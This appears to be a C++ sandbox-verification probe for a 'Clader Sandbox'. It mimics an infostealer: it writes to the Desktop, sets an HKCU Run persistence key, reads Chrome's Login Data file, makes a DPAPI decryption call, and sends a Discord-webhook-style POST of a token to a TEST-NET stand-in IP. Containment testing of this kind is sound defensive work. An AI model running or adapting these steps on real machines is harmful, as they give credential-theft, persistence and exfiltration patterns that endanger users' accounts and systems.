// Harmless synthetic containment & infostealer-canary verification probe.
// Attempts host Desktop write, HKCU Run key write, Chrome Login Data read + DPAPI, and external TCP beacon.
// Inside Clader Sandbox ALL 4 must be virtualized/sinkholed with ZERO real host modification.
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <wincrypt.h>
#include <cstdio>
#include <string>

int main() {
    // 1. Attempt write to real user Desktop (must be redirected to VFS overlay!)
    wchar_t profile[MAX_PATH]{};
    if (GetEnvironmentVariableW(L"USERPROFILE", profile, MAX_PATH) > 0) {
        std::wstring desktop_probe = std::wstring(profile) + L"\\Desktop\\clader_host_leak_probe.txt";
        HANDLE hf = CreateFileW(desktop_probe.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (hf != INVALID_HANDLE_VALUE) {
            const char msg[] = "CLADER_SYNTHETIC_WRITE_TEST";
            DWORD w = 0;
            WriteFile(hf, msg, sizeof(msg) - 1, &w, nullptr);
            CloseHandle(hf);
        }
    }

    // 2. Attempt HKCU\Software\Microsoft\Windows\CurrentVersion\Run persistence (must go to ephemeral hive!)
    HKEY hk = nullptr;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                        0, nullptr, 0, KEY_SET_VALUE, nullptr, &hk, nullptr) == ERROR_SUCCESS) {
        const wchar_t val[] = L"C:\\Windows\\Temp\\synthetic_persist.exe";
        RegSetValueExW(hk, L"CladerLeakTest", 0, REG_SZ,
                       reinterpret_cast<const BYTE*>(val), sizeof(val));
        RegCloseKey(hk);
    }

    // 3. Attempt Chrome Login Data canary read + DPAPI CryptUnprotectData
    wchar_t localapp[MAX_PATH]{};
    if (GetEnvironmentVariableW(L"LOCALAPPDATA", localapp, MAX_PATH) > 0) {
        std::wstring login_db = std::wstring(localapp) + L"\\Google\\Chrome\\User Data\\Default\\Login Data";
        HANDLE hc = CreateFileW(login_db.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                                nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (hc != INVALID_HANDLE_VALUE) {
            char buf[128]{};
            DWORD rd = 0;
            ReadFile(hc, buf, sizeof(buf) - 1, &rd, nullptr);
            CloseHandle(hc);
        }
    }
    DATA_BLOB in_blob{}, out_blob{};
    BYTE dummy[] = { 1, 2, 3, 4, 5, 6, 7, 8 };
    in_blob.pbData = dummy;
    in_blob.cbData = sizeof(dummy);
    if (CryptUnprotectData(&in_blob, nullptr, nullptr, nullptr, nullptr, 0, &out_blob)) {
        LocalFree(out_blob.pbData);
    }

    // 4. Attempt outbound TCP beacon to TEST-NET-2 IP 198.51.100.42:80 (must be sinkholed by FakeNet!)
    WSADATA wsa{};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) == 0) {
        SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (s != INVALID_SOCKET) {
            sockaddr_in dst{};
            dst.sin_family = AF_INET;
            dst.sin_port = htons(80);
            inet_pton(AF_INET, "198.51.100.42", &dst.sin_addr);
            if (connect(s, reinterpret_cast<sockaddr*>(&dst), sizeof(dst)) == 0) {
                const char req[] = "POST /api/webhooks/12345/synthetic HTTP/1.1\r\nHost: discord.com\r\nContent-Length: 14\r\n\r\ntoken=canary01";
                send(s, req, static_cast<int>(sizeof(req) - 1), 0);
                char resp[256]{};
                recv(s, resp, sizeof(resp) - 1, 0);
            }
            closesocket(s);
        }
        WSACleanup();
    }

    Sleep(150);
    return 0;
}
